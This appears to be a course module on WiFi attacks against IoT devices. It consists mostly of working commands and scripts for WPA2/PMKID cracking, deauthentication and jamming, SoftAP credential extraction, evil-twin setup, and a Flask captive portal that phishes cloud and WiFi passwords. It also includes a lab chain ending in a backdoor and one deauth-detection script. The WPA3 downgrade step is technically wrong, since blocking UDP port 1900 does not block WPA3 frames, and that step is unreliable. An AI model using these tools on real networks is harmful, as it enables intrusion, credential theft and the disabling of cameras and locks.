# WiFi Hacking for IoT Devices

## Learning Objectives
- Understand WiFi security protocols and their weaknesses in IoT contexts
- Perform WiFi reconnaissance and device fingerprinting
- Attack WPA2/WPA3 networks hosting IoT devices
- Exploit WiFi provisioning vulnerabilities in IoT
- Perform evil twin and rogue AP attacks targeting IoT

## 1. WiFi Fundamentals for IoT Security

### 1.1 IoT WiFi Landscape
```
Common IoT WiFi Configurations:
┌─────────────────────────────────────────────────┐
│                 Home Network                     │
│                                                  │
│  ┌──────────┐     ┌──────────┐   ┌──────────┐  │
│  │Smart Hub │     │IP Camera │   │Thermostat│  │
│  │WPA2-PSK  │     │WPA2-PSK  │   │WPA2-PSK  │  │
│  └────┬─────┘     └────┬─────┘   └────┬─────┘  │
│       │                │              │         │
│       └────────┬───────┴──────┬───────┘         │
│                │              │                  │
│          ┌─────┴─────┐  ┌────┴────┐             │
│          │  Router    │  │ Cloud   │             │
│          │ (Gateway)  │  │ Server  │             │
│          └───────────┘  └─────────┘             │
└─────────────────────────────────────────────────┘

IoT WiFi Security Issues:
- Many devices only support WPA2-PSK (no Enterprise/802.1X)
- Hardcoded WiFi credentials in firmware
- Insecure provisioning (WiFi Direct, SoftAP)
- No network segmentation
- Devices cannot be patched/updated easily
- Limited crypto capabilities (older chipsets)
```

### 1.2 WiFi Reconnaissance
```bash
# Put adapter into monitor mode
sudo airmon-ng check kill
sudo airmon-ng start wlan0

# Passive scanning - discover all networks
sudo airodump-ng wlan0mon

# Target specific channel and BSSID
sudo airodump-ng wlan0mon -c 6 --bssid AA:BB:CC:DD:EE:FF -w capture

# Identify IoT devices by OUI (MAC prefix)
# Common IoT manufacturers:
# Espressif (ESP8266/ESP32): 24:0A:C4, 30:AE:A4, A4:CF:12, CC:50:E3
# Tuya: D8:F1:5B
# Raspberry Pi: B8:27:EB, DC:A6:32, E4:5F:01
# Amazon (Echo/Ring): F0:F0:A4, 74:C2:46
# Google (Nest): F4:F5:D8, 54:60:09
# Philips Hue: 00:17:88
# Samsung SmartThings: D0:52:A8, 28:6D:97

# OUI lookup script
#!/bin/bash
MAC=$1
OUI=$(echo $MAC | cut -d: -f1-3 | tr ':' '-' | tr 'a-f' 'A-F')
curl -s "https://api.macvendors.com/$OUI"

# Detect hidden IoT networks
sudo airodump-ng wlan0mon --essid-regex ".*" | grep "<length:"

# WiFi probe request analysis (device profiling)
sudo tshark -i wlan0mon -Y "wlan.fc.type_subtype == 4" \
  -T fields -e wlan.sa -e wlan_mgt.ssid | sort -u
```

### 1.3 IoT Device WiFi Fingerprinting
```python
#!/usr/bin/env python3
"""Fingerprint IoT devices on WiFi networks"""

from scapy.all import *
from collections import defaultdict
import json

class IoTWiFiFingerprinter:
    def __init__(self, interface="wlan0mon"):
        self.interface = interface
        self.devices = defaultdict(lambda: {
            "mac": "", "oui": "", "probes": [],
            "data_rates": [], "channels": set(),
            "signal_strength": [], "type": "unknown"
        })
        self.iot_oui_db = {
            "24:0a:c4": "Espressif (ESP8266/ESP32)",
            "30:ae:a4": "Espressif (ESP8266/ESP32)",
            "a4:cf:12": "Espressif (ESP8266/ESP32)",
            "cc:50:e3": "Espressif (ESP8266/ESP32)",
            "d8:f1:5b": "Tuya Smart Device",
            "b8:27:eb": "Raspberry Pi",
            "dc:a6:32": "Raspberry Pi",
            "00:17:88": "Philips Hue",
            "f0:f0:a4": "Amazon Echo/Ring",
            "54:60:09": "Google Nest",
            "d0:52:a8": "Samsung SmartThings",
        }

    def identify_oui(self, mac):
        prefix = mac.lower()[:8]
        return self.iot_oui_db.get(prefix, "Unknown")

    def process_packet(self, pkt):
        if pkt.haslayer(Dot11):
            mac = pkt[Dot11].addr2
            if mac:
                self.devices[mac]["mac"] = mac
                self.devices[mac]["oui"] = self.identify_oui(mac)

                # Capture probe requests
                if pkt.haslayer(Dot11ProbeReq):
                    ssid = pkt[Dot11Elt].info.decode(errors='ignore')
                    if ssid and ssid not in self.devices[mac]["probes"]:
                        self.devices[mac]["probes"].append(ssid)

                # Signal strength
                if pkt.haslayer(RadioTap):
                    dbm = pkt[RadioTap].dBm_AntSignal
                    if dbm:
                        self.devices[mac]["signal_strength"].append(dbm)

    def scan(self, duration=120):
        print(f"[*] Scanning for IoT devices for {duration}s...")
        sniff(iface=self.interface, prn=self.process_packet,
              timeout=duration, store=False)

        # Classify devices
        iot_devices = []
        for mac, info in self.devices.items():
            if info["oui"] != "Unknown":
                info["type"] = "iot"
                iot_devices.append(info)
                print(f"[+] IoT Device: {mac} - {info['oui']}")
                if info["probes"]:
                    print(f"    Probing for: {', '.join(info['probes'])}")

        return iot_devices

scanner = IoTWiFiFingerprinter()
devices = scanner.scan(duration=60)
```

## 2. WPA2/WPA3 Attacks in IoT Context

### 2.1 WPA2-PSK Cracking
```bash
# Capture WPA2 handshake
sudo airodump-ng wlan0mon -c 6 --bssid AA:BB:CC:DD:EE:FF -w handshake

# Deauthenticate IoT device to force reconnection
# IoT devices auto-reconnect quickly, making this very effective
sudo aireplay-ng -0 5 -a AA:BB:CC:DD:EE:FF -c <iot_device_mac> wlan0mon

# Verify handshake captured
aircrack-ng handshake-01.cap

# Crack with wordlist
aircrack-ng handshake-01.cap -w /usr/share/wordlists/rockyou.txt

# Crack with hashcat (GPU-accelerated)
# Convert to hashcat format
hcxpcapngtool -o hash.hc22000 handshake-01.cap

# Dictionary attack
hashcat -m 22000 hash.hc22000 /usr/share/wordlists/rockyou.txt

# Rule-based attack (common IoT password patterns)
hashcat -m 22000 hash.hc22000 /usr/share/wordlists/rockyou.txt -r /usr/share/hashcat/rules/best64.rule

# Mask attack for common IoT default passwords
# Many IoT routers use 8-digit numeric passwords
hashcat -m 22000 hash.hc22000 -a 3 ?d?d?d?d?d?d?d?d

# IoT-specific password patterns
# SerialNumber-based: ABC12345
hashcat -m 22000 hash.hc22000 -a 3 ?u?u?u?d?d?d?d?d
```

### 2.2 PMKID Attack (Clientless)
```bash
# PMKID attack - no client needed, perfect for IoT APs
# Many IoT devices run SoftAP with WPA2
sudo hcxdumptool -i wlan0mon --enable_status=1 -o pmkid.pcapng \
  --filterlist_ap=AA:BB:CC:DD:EE:FF --filtermode=2

# Convert and crack
hcxpcapngtool -o pmkid.hc22000 pmkid.pcapng
hashcat -m 22000 pmkid.hc22000 /usr/share/wordlists/rockyou.txt
```

### 2.3 WPA3 Dragonfly Handshake Attacks
```bash
# Dragonblood attacks against WPA3
# Install Dragonblood tools
git clone https://github.com/vanhoefm/dragonblood.git
cd dragonblood

# Side-channel attack (timing-based)
python3 dragontime.py -i wlan0mon -t AA:BB:CC:DD:EE:FF -d <client_mac>

# Cache-based attack
python3 dragoncache.py -i wlan0mon -t AA:BB:CC:DD:EE:FF

# WPA3 transition mode downgrade
# Force WPA2 by blocking WPA3 frames
sudo iptables -A OUTPUT -p udp --dport 1900 -j DROP
# Create evil twin with WPA2 only
```

## 3. IoT WiFi Provisioning Attacks

### 3.1 SoftAP/WiFi Direct Exploitation
```bash
# Many IoT devices create temporary AP for setup
# Scan for IoT setup networks
sudo airodump-ng wlan0mon --essid-regex "(Setup|Config|Smart|IoT|Device)"

# Common IoT SoftAP patterns:
# "SmartDevice_XXXX" (last 4 of MAC)
# "ESP_XXXXXX"
# "Tuya_XXXX"
# "Ring-XXXXXX"

# Connect to IoT SoftAP (usually open or WPA2 with default password)
nmcli device wifi connect "SmartDevice_A1B2" password "12345678"

# Once connected, scan for configuration endpoints
nmap -sV -p 1-65535 192.168.4.1

# Common IoT config endpoints on SoftAP
curl http://192.168.4.1/config
curl http://192.168.4.1/wifi
curl http://192.168.4.1/api/wifi/scan
curl http://192.168.4.1/api/wifi/connect -d '{"ssid":"target","password":"pass"}'

# Extract stored WiFi credentials
curl http://192.168.4.1/api/wifi/saved
curl http://192.168.4.1/wificonf.json
```

### 3.2 EZ-Mode / SmartConfig Sniffing
```python
#!/usr/bin/env python3
"""Sniff TI SmartConfig / Espressif SmartConfig provisioning"""

from scapy.all import *

class SmartConfigSniffer:
    """
    SmartConfig encodes WiFi credentials in packet lengths.
    By monitoring multicast/broadcast packets during provisioning,
    we can extract the target SSID and password.
    """
    def __init__(self, interface="wlan0mon"):
        self.interface = interface
        self.lengths = []
        self.found_credentials = False

    def packet_handler(self, pkt):
        if pkt.haslayer(Dot11) and pkt.type == 2:  # Data frames
            # SmartConfig uses specific multicast addresses
            dst = pkt[Dot11].addr1
            if dst and dst.startswith("01:00:5e"):
                length = len(pkt)
                self.lengths.append(length)

                # SmartConfig encoding analysis
                if len(self.lengths) > 100:
                    self._decode_smartconfig()

    def _decode_smartconfig(self):
        """Attempt to decode SmartConfig packet length encoding"""
        # Simplified - actual implementation depends on vendor
        # Length patterns encode: password_len, ssid_len, password, ssid
        unique_lengths = sorted(set(self.lengths))
        print(f"[*] Captured {len(self.lengths)} packets, {len(unique_lengths)} unique lengths")
        print(f"[*] Length distribution: {unique_lengths[:20]}")

        # Analysis would extract credentials from length encoding
        # This varies by SmartConfig implementation version

    def sniff(self, duration=120):
        print(f"[*] Sniffing for SmartConfig provisioning ({duration}s)...")
        print("[*] Trigger device provisioning now!")
        sniff(iface=self.interface, prn=self.packet_handler,
              timeout=duration, store=False)

sniffer = SmartConfigSniffer()
sniffer.sniff()
```

## 4. Evil Twin & Rogue AP Attacks

### 4.1 IoT-Targeted Evil Twin
```bash
# Create evil twin of IoT network
# Step 1: Get target AP details
sudo airodump-ng wlan0mon -c 6 --bssid AA:BB:CC:DD:EE:FF

# Step 2: Create evil twin with hostapd
cat > /tmp/hostapd.conf << EOF
interface=wlan1
driver=nl80211
ssid=IoT_Home_Network
hw_mode=g
channel=6
wmm_enabled=0
macaddr_acl=0
auth_algs=1
wpa=2
wpa_passphrase=password123
wpa_key_mgmt=WPA-PSK
wpa_pairwise=CCMP
EOF

sudo hostapd /tmp/hostapd.conf

# Step 3: Setup DHCP and routing
cat > /tmp/dnsmasq.conf << EOF
interface=wlan1
dhcp-range=192.168.4.2,192.168.4.30,255.255.255.0,12h
dhcp-option=3,192.168.4.1
dhcp-option=6,192.168.4.1
server=8.8.8.8
log-queries
log-dhcp
EOF

sudo dnsmasq -C /tmp/dnsmasq.conf

# Step 4: Enable IP forwarding and NAT
sudo sysctl net.ipv4.ip_forward=1
sudo iptables -t nat -A POSTROUTING -o eth0 -j MASQUERADE
sudo iptables -A FORWARD -i wlan1 -o eth0 -j ACCEPT

# Step 5: Deauth IoT devices from legitimate AP
sudo aireplay-ng -0 0 -a AA:BB:CC:DD:EE:FF wlan0mon
# IoT devices will auto-reconnect to evil twin
```

### 4.2 Captive Portal for IoT Credential Harvesting
```python
#!/usr/bin/env python3
"""Captive portal to harvest IoT cloud credentials"""

from flask import Flask, request, render_template_string, redirect
import logging

app = Flask(__name__)
logging.basicConfig(filename='captured_creds.log', level=logging.INFO)

PORTAL_HTML = """
<!DOCTYPE html>
<html>
<head><title>Smart Home Hub - Reconnection Required</title></head>
<body style="font-family: Arial; max-width: 500px; margin: 50px auto; padding: 20px;">
<h2>Smart Home Hub - Network Update</h2>
<p>Your smart home hub needs to reconnect. Please enter your account credentials.</p>
<form method="POST" action="/login">
    <label>Email:</label><br>
    <input type="email" name="email" style="width:100%; padding:8px; margin:5px 0;"><br>
    <label>Password:</label><br>
    <input type="password" name="password" style="width:100%; padding:8px; margin:5px 0;"><br>
    <label>WiFi Password:</label><br>
    <input type="password" name="wifi_pass" style="width:100%; padding:8px; margin:5px 0;"><br>
    <button type="submit" style="background:#007bff; color:white; padding:10px 30px; border:none; cursor:pointer; margin-top:10px;">
        Reconnect
    </button>
</form>
</body></html>
"""

@app.route('/')
def portal():
    return render_template_string(PORTAL_HTML)

@app.route('/login', methods=['POST'])
def capture():
    email = request.form.get('email', '')
    password = request.form.get('password', '')
    wifi_pass = request.form.get('wifi_pass', '')
    logging.info(f"CAPTURED - Email: {email}, Password: {password}, WiFi: {wifi_pass}")
    print(f"[+] Credentials captured! Email: {email}")
    return redirect("http://192.168.4.1/success")

@app.route('/success')
def success():
    return "<h2>Reconnection successful! Your devices will reconnect shortly.</h2>"

# Redirect all DNS to captive portal
# sudo iptables -t nat -A PREROUTING -p tcp --dport 80 -j REDIRECT --to-port 5000
# sudo iptables -t nat -A PREROUTING -p tcp --dport 443 -j REDIRECT --to-port 5000

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=5000)
```

## 5. WiFi Deauthentication & Jamming

### 5.1 Targeted IoT Deauth
```bash
# Continuous deauth of specific IoT device
# This can disable security cameras, door locks, etc.
sudo aireplay-ng -0 0 -a <AP_BSSID> -c <IOT_DEVICE_MAC> wlan0mon

# MDK4 for mass deauth
sudo mdk4 wlan0mon d -B AA:BB:CC:DD:EE:FF

# Selective jamming with mdk4
# Target only specific SSIDs
echo "IoT_Network" > /tmp/target_ssids.txt
sudo mdk4 wlan0mon d -w /tmp/target_ssids.txt

# WiFi beacon flood (confuse IoT auto-connect)
sudo mdk4 wlan0mon b -f /tmp/target_ssids.txt -s 1000
```

### 5.2 Detecting WiFi Attacks on IoT
```python
#!/usr/bin/env python3
"""Detect deauth attacks targeting IoT devices"""

from scapy.all import *
from collections import defaultdict
import time

class DeauthDetector:
    def __init__(self, interface="wlan0mon"):
        self.interface = interface
        self.deauth_count = defaultdict(int)
        self.alert_threshold = 10
        self.window = 60  # seconds
        self.timestamps = defaultdict(list)

    def packet_handler(self, pkt):
        if pkt.haslayer(Dot11Deauth) or pkt.haslayer(Dot11Disas):
            target = pkt[Dot11].addr1
            source = pkt[Dot11].addr2
            now = time.time()

            key = f"{source}->{target}"
            self.timestamps[key].append(now)

            # Clean old entries
            self.timestamps[key] = [t for t in self.timestamps[key] if now - t < self.window]

            if len(self.timestamps[key]) >= self.alert_threshold:
                print(f"[ALERT] Deauth attack detected!")
                print(f"  Source: {source}")
                print(f"  Target: {target}")
                print(f"  Count: {len(self.timestamps[key])} in {self.window}s")

    def monitor(self):
        print("[*] Monitoring for WiFi attacks on IoT devices...")
        sniff(iface=self.interface, prn=self.packet_handler, store=False)

detector = DeauthDetector()
detector.monitor()
```

## 6. Hands-On Lab: WiFi IoT Attack Chain

### Complete Attack Scenario
```
Target: Smart Home Network with IoT devices

Phase 1 - Reconnaissance:
1. Identify IoT network and connected devices
2. Fingerprint devices by OUI and probe requests
3. Map network topology

Phase 2 - Initial Access:
4. Capture WPA2 handshake via IoT device deauth
5. Crack PSK (IoT networks often have weak passwords)
6. OR: Attack SoftAP provisioning of new IoT device

Phase 3 - MITM & Exploitation:
7. Join network with cracked credentials
8. ARP spoof IoT devices
9. Intercept cloud communications
10. Extract API keys and tokens

Phase 4 - Persistence:
11. Deploy rogue AP as backup access
12. Modify IoT device DNS settings
13. Install persistent backdoor
```

### Exercise Checklist
1. Set up monitor mode and scan for IoT networks
2. Identify at least 3 IoT devices by MAC OUI
3. Capture WPA2 handshake from an IoT device
4. Crack the PSK using GPU-accelerated hashcat
5. Perform evil twin attack on IoT network
6. Intercept IoT device provisioning traffic
7. Document all findings with evidence

## Summary
- IoT WiFi networks are high-value targets with weak security
- Device fingerprinting via OUI, probes, and behavior patterns
- WPA2 attacks are highly effective against IoT (weak PSKs, auto-reconnect)
- Provisioning protocols (SmartConfig, SoftAP) leak credentials
- Evil twin attacks exploit IoT auto-reconnect behavior
- WiFi deauth can disable critical IoT security devices

---
*Next: [BLE Exploitation](ble-exploitation.md)*
